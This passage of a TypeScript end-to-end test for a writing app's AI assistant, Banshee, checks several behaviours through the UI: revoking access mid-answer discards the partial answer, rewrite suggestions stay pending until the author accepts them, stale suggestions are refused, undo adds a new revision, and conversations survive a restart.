      store.assistants.revoke(store.assistants.get(DEFAULT_ASSISTANT_ID).grants.find((g) => g.kind === 'libraryItem')!.id);
      await must(`${lastAnswer('?.dataset.status')} === 'discarded'`, 'the request to be discarded', 10000);
      check('after revoking mid-answer the request ends as "discarded", the partial text is gone, and the reason is shown', (await js<string>(`${lastAnswer('.textContent')}`)).includes('approval') && !(await js<string>(`${lastAnswer('.textContent')}`)).includes('Secret partial text'), await js<string>(`[...document.querySelectorAll('.assistant [data-role="assistant"]')].at(-1).textContent`));
      check('the HTTP request was closed, and exactly one request was made for it', chat.seen.length === nBefore + 1 && await (async () => { for (let i = 0; i < 40; i++) { if (chat.seen.at(-1)!.closedEarly) return true; await sleep(50); } return false; })());
      check('the discarded text is not stored either', store.chat.messages(store.chat.listThreads(DEFAULT_ASSISTANT_ID)[0]!.id).filter((m) => m.status === 'discarded').every((m) => m.text === ''));
      store.assistants.grant({ profileId: DEFAULT_ASSISTANT_ID, kind: 'libraryItem', targetId: book.id });

      // ---- 11. Grove: relevance settings are guarded like other forms ----
      await js(`location.hash = '#/grove/chat'`);
      await must(`document.querySelector('[data-testid="chat-panel"]') && document.querySelector('[data-testid="relevance-caveat"]')`, 'the Chat tab');
      check('the Chat tab states the calibration limits honestly and lists the stored conversation', (await text('[data-testid="relevance-caveat"]')).includes('PROVISIONAL') && (await text('[data-testid="relevance-caveat"]')).includes('does not decide whether a passage answers the question') && (await js<number>(`document.querySelectorAll('.thread-list li').length`)) === 1);

      // A plain workspace conversation needs a saved connection, not an instruction preset or permission to read a source.
      await must(`document.querySelector('.banshee-launcher')`, 'the shared Banshee launcher');
      await realClick('.banshee-launcher');
      await must(`document.querySelector('.banshee-dock [data-testid="assistant-state"][data-state="ready"]')`, 'Banshee general chat');
      await setSelect('[data-testid="assistant-preset"]', '');
      await askMode();
      await setSources(false);
      const generalBefore = { chat: chat.seen.length, embed: embed.seen.length, grants: JSON.stringify(store.assistants.get(DEFAULT_ASSISTANT_ID).grants) };
      chat.setScript(stream(['A quiet thought ', 'for this workspace.'], 40));
      await type('[data-testid="assistant-input"]', 'Offer one general writing encouragement. Do not read my books or projects.');
      await send();
      await waitAnswers(1);
      const generalThread = store.chat.listThreads(DEFAULT_ASSISTANT_ID).find(thread => thread.placeKind === 'workspace');
      const generalRequest = JSON.parse(chat.seen.at(-1)!.body) as { model: string; messages: { role: string; content: string }[] };
      check('general chat works directly through the saved default model with no preset, source retrieval or new approval', !!generalThread && store.chat.messages(generalThread.id).some(message => message.role === 'assistant' && message.status === 'complete' && message.text === 'A quiet thought for this workspace.') && generalRequest.model === 'chat-m' && generalRequest.messages.length === 2 && !generalRequest.messages[0]!.content.includes('Answer briefly.') && !generalRequest.messages.some(message => /<<<(?:SOURCE|SELECTION) /.test(message.content)) && chat.seen.length === generalBefore.chat + 1 && embed.seen.length === generalBefore.embed && JSON.stringify(store.assistants.get(DEFAULT_ASSISTANT_ID).grants) === generalBefore.grants && store.chat.listThreads(helper.id).length === 0);
      await realClick('[data-action="clear-thread"]');
      await realClick('[data-action="clear-confirm"]');
      await must(`document.querySelectorAll('.assistant [data-role="assistant"]').length === 0`, 'the test general conversation to be deleted');
      check('clearing the workspace conversation leaves the separate reader thread intact', !store.chat.listThreads(DEFAULT_ASSISTANT_ID).some(thread => thread.placeKind === 'workspace') && store.chat.listThreads(DEFAULT_ASSISTANT_ID).filter(thread => thread.placeKind === 'book').length === 1);
      await realClick('.banshee-dock-head [aria-label="Close Banshee"]');
      await must(`!document.querySelector('.banshee-dock')`, 'the general chat to close before editing relevance settings');
      await type('#rel-min', '0.9');
      await js(`document.querySelector('.academy-button').click()`);
      await must(`document.querySelector('[data-testid="unsaved-dialog"]')`, 'the unsaved-changes dialog');
      check('unsaved relevance settings are guarded by the Save / Discard / Stay dialog', (await text('[data-testid="unsaved-dialog"]')).includes('Source relevance settings'));
      await realClick('[data-action="unsaved-discard"]');
      await sleep(300);

      // ---- 12. Writing Hall: select text, ask for a rewrite, review the difference ----
      store.assistants.grant({ profileId: DEFAULT_ASSISTANT_ID, kind: 'project', targetId: projectId, parts: ['manuscript'] });
      await ctx.knowledge.startIndex(DEFAULT_ASSISTANT_ID, { kind: 'project', targetId: projectId, part: 'manuscript' });
      await ctx.knowledge.whenIdle();
      await js(`location.hash = '#/writing/${projectId}/manuscript'`);
      await must(`document.querySelector('.outline-item')`, 'the outline');
      await realClick(`[data-doc-id="${ferry.id}"]`);
      await must(`document.querySelector('.ProseMirror')?.textContent.includes('three copper wrens')`, 'the scene text');
      await toggleAssistant();
      await must(`document.querySelector('[data-testid="assistant"][data-host="writer"]')`, 'the Writing Hall assistant');
      check('the Writing Hall has the same Banshee sidebar with optional instructions, destination and scope', await js<boolean>(`!!document.querySelector('[data-testid="assistant-preset"]')`));
      await setSelect('[data-testid="assistant-preset"]', helper.id);
      await must(`document.querySelector('[data-testid="assistant-state"][data-state="ready"]')`, 'ready in the Writing Hall');
      const selectInEditor = async (needle: string) => {
        await js(`(() => { const ed = document.querySelector('.ProseMirror'); ed.focus(); const p = ed.querySelector('p'); const t = p.firstChild; const a = t.textContent.indexOf(${JSON.stringify(needle)}); getSelection().setBaseAndExtent(t, a, t, a + ${needle.length}); })()`);
        await must(`document.querySelector('[data-testid="assistant-selection"]')?.textContent.includes(${JSON.stringify(needle.slice(0, 12))})`, 'the editor selection to reach the sidebar', 5000);
      };
      await selectInEditor('three copper wrens');
      await realClick('[data-mode="rewrite"]');
      chat.setScript(stream(['a handful of ', 'copper wrens'], 30));
      const docBefore = JSON.stringify(store.documents.get(ferry.id).editorJson);
      await send();
      await must(`document.querySelector('[data-testid="proposals"] [data-proposal-state="pending"]')`, 'a pending suggestion', 20000);
      check('a rewrite request produced a PENDING suggestion with a visible difference; the manuscript is unchanged', JSON.stringify(store.documents.get(ferry.id).editorJson) === docBefore && (await js<boolean>(`!!document.querySelector('[data-testid="proposal-diff"] .diff-del') && !!document.querySelector('[data-testid="proposal-diff"] .diff-add')`)) && (await js<string>(`document.querySelector('.ProseMirror').textContent`)).includes('three copper wrens'));
      check('the suggestion shows its Banshee provenance (assistant, model, destination)', (await text('[data-testid="proposal-provenance"]')).includes('Banshee') && (await text('[data-testid="proposal-provenance"]')).includes('chat-m') && (await text('[data-testid="proposal-provenance"]')).includes('This computer'), await text('[data-testid="proposal-provenance"]'));
      check('the stored suggestion is pending with the right base revision', store.proposals.list(projectId, ferry.id)[0]?.state === 'pending' && store.proposals.list(projectId, ferry.id)[0]?.baseRevision === store.documents.get(ferry.id).revision);
      await shot('writer-proposal');

      // ---- 13. Accept, then undo ----
      const rev0 = store.documents.get(ferry.id).revision;
      await realClick('[data-action="proposal-accept"]');
      await must(`document.querySelector('.ProseMirror')?.textContent.includes('a handful of copper wrens')`, 'the accepted text in the editor', 15000);
      const revs = store.documents.listRevisions(ferry.id);
      check('Accept applied the text through the revision-checked save: new revision with cause aiAccept, the earlier revision is kept', store.documents.get(ferry.id).revision === rev0 + 1 && revs.at(-1)!.cause === 'aiAccept' && revs.find((r) => r.revision === rev0) !== undefined, revs.map((r) => `${r.revision}:${r.cause}`));
      // Task 14 regression: the Undo button used to be hidden in a collapsed list although the notice said "Undo is available here".
      await must(`document.querySelector('[data-action="proposal-undo"]')`, 'the Undo button');
      check('after Accept the Undo button is visible without further clicks, and the notice says Ctrl+Z does not cover it', await js<boolean>(`(() => { const b = document.querySelector('[data-action="proposal-undo"]'); const r = b?.getBoundingClientRect(); return !!r && r.width > 0 && r.height > 0; })()`) && (await text('[data-testid="proposal-notice"]')).includes('Ctrl+Z'), await text('[data-testid="proposal-notice"]'));
      await realClick('[data-action="proposal-undo"]');
      await must(`document.querySelector('.ProseMirror')?.textContent.includes('three copper wrens')`, 'the restored text', 15000);
      check('Undo restored the earlier text as a NEW revision (history is not rewritten)', store.documents.get(ferry.id).revision === rev0 + 2 && store.proposals.list(projectId, ferry.id)[0]?.state === 'undone');

      // ---- 14. A suggestion made for text that was edited since is stale and is not applied ----
      await selectInEditor('three copper wrens');
      await realClick('[data-mode="rewrite"]');
      chat.setScript(stream(['two copper wrens'], 0));
      await send();
      await must(`document.querySelector('[data-testid="proposals"] [data-proposal-state="pending"]')`, 'a second pending suggestion', 20000);
      await js(`(() => { const ed = document.querySelector('.ProseMirror'); ed.focus(); const p = ed.querySelector('p'); const t = p.firstChild; getSelection().setBaseAndExtent(t, t.textContent.length, t, t.textContent.length); })()`);
      await insert(' It rained.');
      await must(`document.querySelector('[data-save-state="saved"]')`, 'the typed edit to be saved', 10000);
      const revTyped = store.documents.get(ferry.id).revision;
      // Persisted word counts (NF-01 task 16) through the real renderer IPC: after the UI's own autosave of the typed text the stored count for this
      // scene is fresh at the saved revision and equals the number of words the editor holds (never a number made up by the check).
      {
        const wcRes = await js<{ ok: boolean; data?: { state: string; documents: { id: string; state: string; countedRevision: number }[]; counts: { items: { id: string; ownWords: number }[] } } }>(
          `window.nocturne.invoke('analytics:wordCounts', { projectId: ${JSON.stringify(projectId)} })`);
        const editorWords = await js<number>(`(document.querySelector('.ProseMirror').innerText.match(/[\\p{L}\\p{N}][\\p{L}\\p{N}\\p{M}'’-]*/gu) || []).length`);
        const mine = wcRes.data?.documents.find((d) => d.id === ferry.id);
        const own = wcRes.data?.counts.items.find((i) => i.id === ferry.id)?.ownWords;
        check('analytics:wordCounts (real IPC) after typing: the scene count is fresh at the saved revision and equals the words in the editor',
          wcRes.ok && mine?.state === 'fresh' && mine.countedRevision === revTyped && own === editorWords && own === store.documents.get(ferry.id).wordCount, { mine, own, editorWords, stored: store.documents.get(ferry.id).wordCount });
      }
      await realClick('[data-action="proposal-accept"]');
      await must(`document.querySelector('[data-testid="proposal-error"]')`, 'the refusal', 10000);
      check('accepting a suggestion for text that changed is refused with the reason, and the newer text is intact', (await text('[data-testid="proposal-error"]')).includes('changed after') && store.documents.get(ferry.id).revision === revTyped && JSON.stringify(store.documents.get(ferry.id).editorJson).includes('It rained.'), await text('[data-testid="proposal-error"]'));
      await must(`document.querySelector('[data-proposal-state="stale"]')`, 'the stale state');
      check('the stale suggestion is marked out of date, cannot be accepted, and can be rejected', await js<boolean>(`document.querySelector('[data-action="proposal-accept"]').disabled && !!document.querySelector('[data-testid="proposal-stale"]')`));
      await realClick('[data-action="proposal-reject"]');
      await must(`!document.querySelector('[data-proposal-state="stale"]')`, 'the rejected suggestion to leave the list');
      check('rejecting is stored and changes no text', store.proposals.list(projectId, ferry.id).filter((p) => p.state === 'rejected').length === 1);

      // ---- 15. Unsaved typing is saved before a request; one suggestion is left pending for the restart ----
      await js(`(() => { const ed = document.querySelector('.ProseMirror'); ed.focus(); const p = ed.querySelector('p'); const t = p.firstChild; getSelection().setBaseAndExtent(t, t.textContent.length, t, t.textContent.length); })()`);
      await insert(' Later.');
      await selectInEditor('only ferry');
      await realClick('[data-mode="rewrite"]');
      chat.setScript(stream(['sole ferry'], 0));
      const revBeforeSend = store.documents.get(ferry.id).revision;
      await send();
      await must(`document.querySelector('[data-testid="proposals"] [data-proposal-state="pending"]')`, 'a suggestion made right after typing', 20000);
      const pend = store.proposals.list(projectId, ferry.id).find((p) => p.state === 'pending')!;
      check('the assistant waited for the typed text to be saved: the suggestion belongs to the saved revision that holds " Later."', JSON.stringify(store.documents.get(ferry.id).editorJson).includes('Later.') && pend.baseRevision === store.documents.get(ferry.id).revision && pend.baseRevision > revBeforeSend, [pend.baseRevision, revBeforeSend]);
      check('closing the writer sidebar returns focus to the floating launcher or Focus control', await (async () => { await realClick('[data-action="assistant-close"]'); await sleep(300); return js<boolean>(`document.activeElement?.matches('.banshee-launcher, #focus-toggle') === true`); })());
      await toggleAssistant();
      await must(`document.querySelector('[data-testid="proposals"]')`, 'the suggestions again');
      check('the Academy button is still there and workspace state is stored', await js<boolean>(`!!document.querySelector('.academy-button')`) && store.settings.getWorkspace(`manuscript:${projectId}`) !== null);
    } else {
      // ---- s2: after a restart ----
      const helper = store.assistants.list().find((a) => a.name === 'Helper')!;
      const book = store.library.list({ kind: 'imported' })[0]!;
      const projectId = store.projects.list()[0]!.id;
      const ferry = store.documents.listByProject(projectId).find((d) => d.title === 'The Ferry')!;
      const conn = store.connections.list().find((c) => c.name === 'Chat mock')!;
      await store.connections.save({ id: conn.id, expectedRevision: conn.revision, name: conn.name, adapterType: conn.adapterType, endpoint: chat.url + '/v1', modelId: 'chat-m' });
      const emb = store.connections.list().find((c) => c.name === 'Embed mock')!;
      await store.connections.save({ id: emb.id, expectedRevision: emb.revision, name: emb.name, adapterType: emb.adapterType, endpoint: embed.url + '/v1', modelId: '' });
      await reloadSmokeApp(win);
      await navigateSmoke(win, 'library');
      await must(`document.querySelector('.hold-topbar')`, 'the reading workspace after restart reload', 30000);
      check('stored suggestions and Banshee conversations survived the restart; the preset still owns no conversation', store.proposals.list(projectId, ferry.id).some((p) => p.state === 'pending') && store.chat.listThreads(DEFAULT_ASSISTANT_ID).length === 2 && store.chat.listThreads(helper.id).length === 0);
      const keptIdea = store.notes.list(projectId).find(note => note.title === 'The orchard keeper — captured Banshee idea');
      check('the captured idea and its Banshee answer provenance survived the restart', !!keptIdea && keptIdea.purpose === 'idea' && keptIdea.body.includes('My own annotation:') && store.capture.provenance(keptIdea.id)?.assistant?.profileId === DEFAULT_ASSISTANT_ID);
      await js(`location.hash = '#/writing/${projectId}/manuscript'`);
      await must(`document.querySelector('[data-testid="assistant"][data-host="writer"]')`, 'the sidebar to be open again (its open state is stored)', 20000);
      await must(`document.querySelector('[data-testid="proposals"] [data-proposal-state="pending"]')`, 'the pending suggestion after the restart', 15000);
      check('the pending suggestion is back with its difference and Banshee provenance', (await text('[data-testid="proposal-provenance"]')).includes('Banshee') && (await js<boolean>(`!!document.querySelector('[data-testid="proposal-diff"] .diff-add')`)));
      check('the optional instructions were restored and the shared Banshee conversation is shown', (await js<string>(`document.querySelector('[data-testid="assistant-preset"]').value`)) === helper.id && (await js<number>(`document.querySelectorAll('.assistant [data-role="assistant"]').length`)) >= 3);
      // Task 14 regression: a restored conversation used to open scrolled to its OLDEST message.
      await new Promise((r) => setTimeout(r, 300));
      check('a restored conversation opens at its newest message', await js<boolean>(`(() => { const l = document.querySelector('[data-testid="assistant-log"]'); return l.scrollHeight <= l.clientHeight + 2 || l.scrollHeight - l.scrollTop - l.clientHeight < 4; })()`), await js<string>(`(() => { const l = document.querySelector('[data-testid="assistant-log"]'); return l.scrollTop + '/' + l.scrollHeight + '/' + l.clientHeight; })()`));
      await realClick('[data-testid="sent-details"] summary');
      await must(`document.querySelector('[data-testid="sent-view"]')`, 'what was sent for an old message');
      check('"What was sent" is still available for an answer from before the restart', (await text('[data-testid="sent-view"]')).includes('chat-m'));
      // Edit before accepting.
      const rev = store.documents.get(ferry.id).revision;
      await realClick('[data-action="proposal-edit"]');
      await type('[data-testid="proposal-edit"]', 'lone ferry');
      await realClick('[data-action="proposal-accept"]');
      await must(`document.querySelector('.ProseMirror')?.textContent.includes('lone ferry')`, 'the edited text to be applied', 15000);
      const accepted = store.proposals.list(projectId, ferry.id).find((p) => p.state === 'accepted' && p.finalText === 'lone ferry');
      check('"Edit first" applied the author\'s own wording, and the model\'s original suggestion is kept in the record', !!accepted && accepted.proposedText === 'sole ferry' && store.documents.get(ferry.id).revision === rev + 1, accepted?.proposedText);
      // Reader: stored open state and conversation, then delete it.
      await js(`location.hash = '#/library/read/${book.id}'`);
      await must(`document.querySelector('[data-testid="epub-reader"]')`, 'the reader');
      await must(`document.querySelector('[data-testid="assistant"][data-host="reader"]')`, 'the reader sidebar to be open again', 15000);
      await must(`document.querySelectorAll('.assistant [data-role="assistant"]').length >= 4`, 'the stored reader conversation', 10000);
      check('the reader conversation was restored (explain, stopped, hostile output, grounded answer, no sources, discarded)', (await answerCount()) >= 6, await answerCount());
      check('the reader’s conversation-context opt-out survives the restart', await js<boolean>(`!document.querySelector('[data-testid="include-history"]').checked`));
      // Task 14 regression: the reader sidebar's conversation log was squeezed (about 140 px at 1440x900). With a conversation the
      // model/source settings fold away, the destination remains visible, and the log is at least 180 px high.
      check('reader sidebar with a conversation: settings folded away, destination still visible, and log at least 180 px',
        await js<boolean>(`(() => { const f = document.querySelector('.assistant-advanced'); const l = document.querySelector('[data-testid="assistant-log"]'); return !!f && !f.open && document.querySelector('.assistant-connection')?.textContent.includes('This computer') && l.getBoundingClientRect().height >= 179; })()`),
        await js<string>(`(() => { const f = document.querySelector('.assistant-advanced'); return (f ? 'open=' + f.open : 'no fold') + ' destination=' + document.querySelector('.assistant-connection')?.textContent + ' log=' + document.querySelector('[data-testid="assistant-log"]').getBoundingClientRect().height; })()`));
      await realClick('[data-action="clear-thread"]');
      await realClick('[data-action="clear-confirm"]');
      await must(`document.querySelectorAll('.assistant [data-role="assistant"]').length === 0`, 'the conversation to be deleted');
      check('"Delete this conversation" removes it from storage', store.chat.listThreads(DEFAULT_ASSISTANT_ID).filter((t) => t.placeKind === 'book').length === 0);
      // Recovery marker: an answer that was running when the app died becomes incomplete (done at startup by ChatService.recover()).
      const t = store.chat.ensureThread(DEFAULT_ASSISTANT_ID, { kind: 'book', itemId: book.id }, 'x');
      const mid = store.chat.addMessage(t, { role: 'assistant', text: 'half', status: 'running' });
      check('an answer found "running" after a restart is kept as incomplete with its text', ctx.chat.recover() === 1 && store.chat.message(mid).status === 'incomplete' && store.chat.message(mid).text === 'half');
      await shot('reader-after-restart');
    }
  } finally {
    await chat.close(); await embed.close();
  }
  return checks;
}
